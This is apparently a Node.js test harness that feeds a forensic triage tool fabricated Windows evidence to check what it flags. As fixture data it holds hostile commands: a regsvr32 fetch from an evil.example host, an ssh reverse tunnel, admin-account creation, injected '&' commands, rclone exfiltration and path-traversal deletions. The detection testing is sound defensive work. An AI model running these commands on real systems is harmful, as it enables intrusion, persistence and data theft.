// Runs docs/worker.js in Node on a handful of made-up files and records, and prints which ones it calls ordinary.
// The readers are stand-ins that say what a test wants said. tests/test_ordinary.py reads it.
// Usage: node worker_ordinary.js <repo>
const path = require("path"), fs = require("fs");
const [root] = process.argv.slice(2);
if (typeof File === "undefined") process.exit(3); // needs Node 20 or later
global.window = {};
global.self = global;
for (const name of ["patterns.js", "worker.js"]) require(path.join(root, "docs", name));
const evidence = path.join(root, "docs", "evidence");
for (const f of fs.readdirSync(evidence).sort()) if (f.endsWith(".js") && !f.endsWith(".make.js")) require(path.join(evidence, f));
global.TRAWL_READ = {};
for (const [kind, reader] of Object.entries(window.TRAWL_READERS || {})) global.TRAWL_READ[kind] = new Function("return (" + reader.toString() + ")()")();
const T = Date.UTC(2026, 2, 7, 9) / 1000, SECRET = "Zx9-made-up-Q7", home = "C:\\Users\\sam\\AppData\\";
const starts = [home + "Local\\Discord\\beacon.exe", home + "Local\\Discord\\Update.exe", home + "Roaming\\Zoom\\svc_update.exe", home + "Roaming\\Zoom\\bin\\Zoom.exe", "C:\\ProgramData\\Adobe\\agent64.exe", "C:\\ProgramData\\Package Cache\\x\\beacon.exe"];
// OneDrive's own tidying after an update, and commands that only look like it.
const od = "C:\\Users\\sam\\AppData\\Local\\Microsoft\\OneDrive\\", cmd = "C:\\Windows\\system32\\cmd.exe", tidy = [`rmdir /s /q "${od}18.025.0204.0009"`, `rmdir /s /q "${od}18.025.0204.0009\\amd64"`, `del /q "${od}Update\\OneDriveSetup.exe"`,
  `rmdir /s /q "${od}18.025.0204.0009" & C:\\x.exe`, `rmdir /s /q "${od}..\\..\\Documents"`, `rmdir /s /q "C:\\Users\\sam\\Documents"`, `start "${od}18.025.0204.0009"`];
const machine = [{ label: "Computer name", value: "PC-7", from: "SYSTEM" }, { label: "Windows installed", value: "2026-03-07 08:30:00", from: "SOFTWARE" }];
const loadPoints = [
  { t: T + 60, kind: "load-point", what: "Run once for each account as it signs in", who: "", path: "regsvr32.exe", command: "regsvr32.exe /s /n /i:U shell32.dll", detail: "Active Setup, {89820200-ECBD-11cf-8B85-00AA005B4340}", from: "SOFTWARE, Wow6432Node\\Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath" },
  { t: T + 61, kind: "load-point", what: "Run once for each account as it signs in", who: "", path: "regsvr32.exe", command: "regsvr32.exe /s /n /i:U shell32.dll", detail: "Active Setup, {89820200-ECBD-11cf-8B85-00AA005B4340}", from: "SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath" },
  // Lookalikes (each given a distinct path or what? Same path/what groups into one finding, so test hostile command in separate group + mixed group below!)
  { t: T + 62, kind: "load-point", what: "Run once for each account as it signs in", who: "", path: "C:\\Windows\\System32\\scrobj.exe", command: "regsvr32.exe /s /n /i:http://evil.example/a.sct scrobj.dll", detail: "Active Setup, {89820200-ECBD-11cf-8B85-00AA005B4340}", from: "SOFTWARE, Wow6432Node\\Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath" },
  { t: T + 63, kind: "load-point", what: "Run once for each account as it signs in", who: "", path: "C:\\Windows\\SysWOW64\\regsvr32.exe", command: "regsvr32.exe /s /n /i:U shell32.dll", detail: "Active Setup, {11111111-2222-3333-4444-555555555555}", from: "SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{11111111-2222-3333-4444-555555555555}, StubPath" },
  { t: T + 64, kind: "load-point", what: "Run once for each account as it signs in", who: "", path: "evil.dll", command: "regsvr32.exe /s /n /i:U evil.dll", detail: "Active Setup, {89820200-ECBD-11cf-8B85-00AA005B4340}", from: "SOFTWARE, Microsoft\\Active Setup\\Installed Components\\{89820200-ECBD-11cf-8B85-00AA005B4340}, StubPath" },
];
// Parts registered for one account: by the program that owns the number, and in the same places under a number of Windows' own.
const WINDOWS_PART = "{0A29FF9E-7F9C-4437-8B11-F424491E3931}", toys = home + "Local\\PowerToys\\";
const parts = [[toys + "PowerToys.exe", "{DD5CACDA-7C2E-4997-A62A-04A597B58F76}"], [toys + "PowerToys.FileExplorerDLLExporter.dll", "{FCDD4EED-41AA-492F-8A84-31A1546226E0}"], [toys + "PowerToys.FileExplorerDLLExporter.dll", "{10144713-1526-46C9-88DA-1FB52807A9FF}"],
  [home + "Local\\Programs\\Python\\Launcher\\pyshellext.amd64.dll", "{BEA218D2-6950-497B-9434-61683EC065FE}"],
  [toys + "WinUI3Apps\\PowerToys.PowerRenameExt.dll", "{0440049F-D1DC-4E46-B27B-98393D79486B}"], [toys + "WinUI3Apps\\PowerToys.PowerRenameExt.dll", WINDOWS_PART], [home + "Local\\SumatraPDF\\PdfPreview.dll", WINDOWS_PART],
  ["C:\\Users\\Public\\PowerToys\\WinUI3Apps\\PowerToys.ImageResizerExt.dll", "{51B4D7E5-7568-4234-B4BB-47FB3C016A69}"]]
  .map(([p, n], i) => ({ t: T + 120 + i, kind: "com-server", what: "COM object registered for one account", who: "sam", path: p, command: p, detail: n + ". The time is when its key last changed", from: "UsrClass.dat, CLSID\\" + n + "\\InprocServer32" }));
// npm's start script, under made-up texts whose numbers are put on the worker's list, and what is not that script.
const npmText = (n) => `#!/usr/bin/env pwsh\n# made-up start script ${n} ${"-".repeat(160)}\nInvoke-Expression "node npm-cli.js $NPM_ARGS"\n`, nodejs = "C:\\Program Files\\nodejs\\";
const scripts = [[nodejs + "npm.ps1", npmText(1)], [nodejs + "npm.ps1", npmText(1).replace(/\n/g, "\r\n")], [nodejs + "npx.ps1", npmText(2)], [nodejs + "npx.ps1", npmText(2) + "C:\\ProgramData\\a.exe\n"], [home + "Roaming\\npm.ps1", npmText(3)], [nodejs + "npm.ps1", npmText(4)],
  [nodejs + "npx.ps1", npmText(5).padEnd(5000) + "C:\\ProgramData\\b.exe\n"]]
  .map(([p, text], i) => ({ t: T + 140 + i, kind: "powershell", what: "PowerShell script ran", who: "sam", path: p, command: text, detail: "", from: "PowerShell.evtx, event 4104" }));
global.TRAWL_READ.registry = { read: () => ({ what: "made up", records: 1, machine, portable: ["Authorized USB", "F:\\"], events: [...loadPoints, ...parts, ...tidy.map((c, i) => ({ t: T + 20 + i, kind: "autostart", what: "Set to start once", who: "sam", path: cmd, command: `${cmd} /q /c ${c}`, detail: "Once " + i, from: "NTUSER.DAT" })), ...starts.map((p, i) => ({ t: T + i, kind: "autostart", what: "Starts at sign-in", who: "sam", path: p, command: `"${p}" --hidden`, detail: "Run key " + i, from: "NTUSER.DAT" }))] }) };
const senders = [["C:\\Users\\Public\\teams.exe", 4e9, 1], ["C:\\Program Files\\Zoom\\bin\\zoom.exe", 4e9, 1], ["C:\\Program Files\\Zoom\\bin\\slack.exe", 60e9, 1], ["C:\\ProgramData\\sync.exe", 4e9, 200],
  // Numbers with no name: one that is the sum of the named ones, one that sent something of its own, and one nobody compared.
  ["program 1", 90e9, 100, 0], ["program 7", 90e9, 100, 1e9], ["program 8", 6e9, 100]];
global.TRAWL_READ.srum = { read: () => ({ what: "made up", records: 1, events: senders.flatMap(([p, sent, hours, apart]) => Array.from({ length: hours }, (_, i) => ({ t: T + i * 3600, kind: "network-use", what: "Sent", who: "sam", path: p, sent: sent / hours, received: 1000, detail: "", from: "SRUDB.dat", ...(apart === undefined ? {} : { apart: apart / hours }) }))) }) };
const sites = ["https://evil.blob.core.windows.net/a.exe", "https://storage.googleapis.com/b.exe", "https://download.microsoft.com/c.exe",
  "http://store-images.s-microsoft.com/image/a", "http://storage.googleapis.com/update-delta/" + "abcdefghijklmnop".repeat(2) + "/2/1/x.crxd", "http://storage.googleapis.com/update-delta-x/a.exe", "https://msftspeechmodelsprod.azureedge.net/SR/a.bin", "https://msftspeechmodels.azureedge.net/SR/a.bin"];
// Who made an account, and when: Windows' setup under its first name, somebody working as Windows now, and setup's name on another day.
const made = [["setup", "WORKGROUP\\WIN-1A2B3C4D5E6$", 0], ["first", "MINWINPC$", 1], ["now", "WORKGROUP\\PC-7$", 2], ["person", "PC-7\\sam", 3], ["later", "WORKGROUP\\WIN-1A2B3C4D5E6$", 40 * 86400], ["like it", "WORKGROUP\\WIN-1A2B3C4D5E6", 4]];
const opened = [
  ["E:\\RM#1\\proposal.docx", "Drive label Authorized USB, serial 5C75-4D3E"],
  ["F:\\Secret\\by_letter.docx", "Drive label Other, serial 7777-8888"],
  ["D:\\de\\archive.zip", "On a CD or DVD (label EXAMPLE CD, serial E297-F1A5)"],
  ["E:\\Secret\\plan.docx", "On a removable drive (label USB, serial 1111-2222)"],
  ["D:\\Docs\\internal.docx", "Drive label Data, serial 1234-5678"],
  ["C:\\Users\\sam\\notes.docx", "Drive label Authorized USB, serial CA0C-7A48"],
  ["D:\\Data\\local.docx", "Drive serial 9999-8888"],
];
const realLinks = global.TRAWL_READ.links;
global.TRAWL_READ.links = { read: (b, w) => (w && w.name === "test.lnk" ? { what: "made up", records: 1, events: opened.map(([p, d], i) => ({ t: T + 80 + i, kind: "opened", what: "Opened", who: "sam", path: p, detail: d, from: "test.lnk" })) } : realLinks.read(b, w)) };
global.TRAWL_READ.logs = global.TRAWL_READ.evtx = { read: () => ({ what: "made up", records: 1,
  accounts: [{ sid: "S-1-5-21-1-2-3-1000", name: "defaultuser0", t: T + 200 }, { sid: "S-1-5-21-1-2-3-1300", name: "newacct", t: T + 300 }],
  events: [
  ...scripts,
  ...sites.map((s, i) => ({ t: T + i, kind: "download", what: "Background transfer", who: "sam", path: "", host: s, detail: s, from: "Bits.evtx, event 59" })),
  ...made.map(([n, who, i]) => ({ t: T + i, kind: "account", what: "Account created", who, path: "", detail: `PC-7\\${n}, S-1-5-21-1-2-3-1001`, from: "Security.evtx, event 4720" })),
  // ANONYMOUS LOGON within minutes of krbtgt vs an hour later, plus non-ANONYMOUS actor near krbtgt.
  { t: T + 100, kind: "account", what: "Account created", who: "NT AUTHORITY\\ANONYMOUS LOGON", path: "", detail: "EXAMPLE\\krbtgt, S-1-5-21-9-8-7-502", from: "Security.evtx, event 4720" },
  { t: T + 105, kind: "group", what: "Added to a group", who: "NT AUTHORITY\\ANONYMOUS LOGON", path: "", detail: "CN=krbtgt,CN=Users,DC=example,DC=test added to EXAMPLE\\Denied RODC", from: "Security.evtx, event 4728" },
  { t: T + 110, kind: "account", what: "Account created", who: "EXAMPLE\\bob", path: "", detail: "EXAMPLE\\sneaky, S-1-5-21-9-8-7-1201", from: "Security.evtx, event 4720" },
  { t: T + 3700, kind: "account", what: "Account created", who: "NT AUTHORITY\\ANONYMOUS LOGON", path: "", detail: "EXAMPLE\\late_anon, S-1-5-21-9-8-7-1202", from: "Security.evtx, event 4720" },
  // defaultuser0 removal on install day vs 5 days later, plus enabled/admin and lookalike defaultuser01.
  { t: T + 200, kind: "account", what: "Account deleted", who: "PC-7\\Admin", path: "", detail: "PC-7\\defaultuser0, S-1-5-21-1-2-3-1000", from: "Security.evtx, event 4726" },
  { t: T + 200, kind: "group", what: "Removed from a group", who: "PC-7\\Admin", path: "", detail: "S-1-5-21-1-2-3-1000 removed from Builtin\\Users", from: "Security.evtx, event 4733" },
  { t: T + 200, kind: "group", what: "Removed from a group", who: "PC-7\\Admin", path: "", detail: "S-1-5-21-1-2-3-1000 removed from PC-7\\None", from: "Security.evtx, event 4729" },
  { t: T + 205, kind: "group", what: "Added to a group", who: "PC-7\\Admin", path: "", detail: "PC-7\\defaultuser0 added to Builtin\\Administrators", from: "Security.evtx, event 4732" },
  { t: T + 206, kind: "account", what: "Account deleted", who: "PC-7\\Admin", path: "", detail: "PC-7\\defaultuser01, S-1-5-21-1-2-3-1099", from: "Security.evtx, event 4726" },
  { t: T + 5 * 86400, kind: "account", what: "Account deleted", who: "PC-7\\Admin", path: "", detail: "PC-7\\defaultuser0, S-1-5-21-1-2-3-1002", from: "Security.evtx, event 4726" },
  // Folding None and Users into Account created (keeping Administrators separate), vs standalone Users addition.
  { t: T + 300, kind: "account", what: "Account created", who: "PC-7\\sam", path: "", detail: "PC-7\\newacct, S-1-5-21-1-2-3-1300", from: "Security.evtx, event 4720" },
  { t: T + 301, kind: "group", what: "Added to a group", who: "PC-7\\sam", path: "", detail: "S-1-5-21-1-2-3-1300 added to PC-7\\None", from: "Security.evtx, event 4728" },
  { t: T + 301, kind: "group", what: "Added to a group", who: "PC-7\\sam", path: "", detail: "S-1-5-21-1-2-3-1300 added to Builtin\\Users", from: "Security.evtx, event 4732" },
  { t: T + 302, kind: "group", what: "Added to a group", who: "PC-7\\sam", path: "", detail: "S-1-5-21-1-2-3-1300 added to Builtin\\Administrators", from: "Security.evtx, event 4732" },
  { t: T + 400, kind: "group", what: "Added to a group", who: "PC-7\\sam", path: "", detail: "PC-7\\existingacct added to Builtin\\Users", from: "Security.evtx, event 4732" },
  ...["a", "b", "c"].map((n, i) => ({ t: T + 50 + i, kind: "service-installed", what: "Service installed", who: "", path: `C:\\Windows\\System32\\${n}svc.exe`, detail: `Name ${n}`, from: "System.evtx, event 7045" }))] }) };
const task = (exec, args = "") => `<?xml version="1.0"?>\n<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Date>2026-03-07T09:00:00</Date></RegistrationInfo><Actions><Exec><Command>${exec}</Command><Arguments>${args}</Arguments></Exec></Actions></Task>`;
const tasks = { root: ["C:\\backdoor.exe"], intel: ["C:\\Intel\\svc.exe", "-connect 203.0.113.9"], ssh: ["C:\\Windows\\System32\\OpenSSH\\ssh.exe", "-N -R 4444:127.0.0.1:3389 u@203.0.113.9"], build: ["C:\\Program Files\\Build\\MSBuild.exe", "C:\\Windows\\debug\\x.xml"],
  updater: ["C:\\Program Files\\Example\\updater.exe", "/background"],
  // A dot in a task's name, or an ending that another kind of record has, does not make it anything else.
  "Updater9.0.1{A1}": ["C:\\Program Files\\Example\\updater.exe", "--wake"], "Updater9.0.2{A2}": ["C:\\PerfLogs\\wake.exe", "--wake"], "sync.evtx": ["C:\\PerfLogs\\sync.exe"],
  "in a part of Windows": ["C:\\Windows\\System32\\wbem\\example.exe"], "in a folder somebody made there": ["C:\\Windows\\SysWOW64\\Update Agent\\agent.exe"] };
const cell = (x) => '"' + String(x).replace(/"/g, '""') + '"';
const still = [["Rank", "Kind", "Name", "Runs", "Where", "Account", "SetUpUtc", "Signed", "Running", "Why", "TurnOff"],
  ["first", "Service", "one", `powershell -c net user admin ${SECRET} /add`, "HKLM", "", "2026-03-07 09:00:00", "", "", "Made up", 'schtasks.exe /change /tn "one" /disable & calc.exe'],
  ...Array.from({ length: 120 }, (_, i) => ["look", "Service", "n" + i, "C:\\x.exe", "HKLM", "", "", "", "", "Made up", ""]), ...Array.from({ length: 7 }, (_, i) => ["ordinary", "Service", "o" + i, "C:\\x.exe", "HKLM", "", "", "", "", "", ""])];
const files = Object.entries({
  "C/Users/sam/NTUSER.DAT": "x", "C/Windows/System32/sru/SRUDB.dat": "x", "C/Windows/System32/winevt/Logs/System.evtx": "x",
  "C/Users/sam/AppData/Roaming/Microsoft/Windows/Recent/test.lnk": "x",
  ...Object.fromEntries(Object.entries(tasks).map(([n, a]) => ["C/Windows/System32/Tasks/" + n, task(...a)])),
  "collection.json": JSON.stringify({ tool: "trawl-collect", version: "made up", looked: [{ id: "iis-logs", found: "many", copied: 0, bytes: 0 }] }),
  "Live/persistence.csv": still.map((r) => r.map(cell).join(",")).join("\r\n"),
  "C/Users/sam/.netrc": `machine a login b password ${SECRET}`, "C/etc/shadow": `root:${SECRET}:1`, "C/inetpub/wp-config.php": `define('DB', '${SECRET}');`, "C/Users/sam/.pgpass": `a:1:b:c:${SECRET}`, "C/inetpub/.htpasswd": `a:${SECRET}`, "C/etc/rsyncd.secrets": `a:${SECRET}`,
  "C/Users/sam/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt": `rclone config create r sftp host 192.0.2.1 user b pass ${SECRET}\nrclone copy C:\\Share r: --sftp-pass ${SECRET}\n`,
}).map(([p, body]) => ({ path: p, file: new File([body], p.split("/").pop()) }));
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
let id = 0;
const waiting = new Map();
const ask = (type, args) => new Promise((done, fail) => { waiting.set(++id, [done, fail]); global.onmessage({ data: { ...args, type, id } }); });
const stop = (message) => { console.error(message); process.exit(1); };
global.postMessage = async (data) => {
  if (data.type === "error") stop(data.message);
  if (data.id) { const [done, fail] = waiting.get(data.id); return data.error ? fail(new Error(data.error)) : done(data.result); }
  if (data.type !== "done") return;
  try {
    const found = (await ask("findings", {})).findings, ev = await ask("evidence", {}), all = await ask("tool", { tool: "collected", limit: 200 }), opened = {};
    for (const f of files) opened[f.path] = await ask("look", { path: f.path }).then((v) => JSON.stringify(v), (e) => e.message);
    const lists = await ask("tool", { tool: "lists", limit: 50 });
    process.stdout.write(JSON.stringify({ findings: found, still: ev.still, opens: all.rows.filter((r) => r.open).map((r) => r.open),
      leaks: [...Object.entries({ ...opened, findings: JSON.stringify(found), still: JSON.stringify(ev), lists: JSON.stringify(lists) })].filter(([, v]) => v.includes(SECRET)).map(([k]) => k),
      named: await ask("named", { marks: [window.V ? 0 : 1] }) }));
    process.stdout.write("", () => process.exit(0));
  } catch (e) { stop(String(e && e.stack || e)); }
};
const source = "(" + window.JEB_WORKER.toString() + ")()", first = "const NPM_OWN = new Set([", mark = new Function("return " + /function markOf\(text\) \{[^]*?\n  \}/.exec(source)[0])();
if (source.split(first).length !== 2) stop("The worker's list of npm's scripts has moved");
(0, eval)(source.replace(first, first + [1, 2, 3, 5].map((n) => mark(npmText(n).trimEnd())).join(", ") + ", "));
global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } });
